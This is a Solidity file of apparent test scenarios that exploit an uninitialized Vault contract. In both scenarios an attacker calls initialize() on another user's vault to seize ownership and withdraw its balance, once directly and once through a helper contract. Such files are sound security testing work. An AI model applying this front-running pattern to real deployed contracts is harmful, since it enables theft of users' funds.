// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario} from "./Scenario.sol";
import {Vault} from "../src/Vault.sol";

/// Carol's vault is already there, only waiting for its second step.
contract BetweenTheSteps is Scenario {
    function exploit() internal override {
        Vault vault = Vault(payable(factory.vaultOf(carol)));
        vault.initialize(attacker);
        vault.withdraw(address(vault).balance);
    }
}

/// Makes a contract the owner, and has it name itself.
contract OwnedByAContract is Scenario {
    function exploit() internal override {
        Taker taker = new Taker();
        taker.take(Vault(payable(factory.vaultOf(carol))), attacker);
    }
}

contract Taker {
    function take(Vault vault, address to) external {
        vault.initialize(address(this));
        vault.withdraw(address(vault).balance);
        payable(to).transfer(address(this).balance);
    }

    receive() external payable {}
}
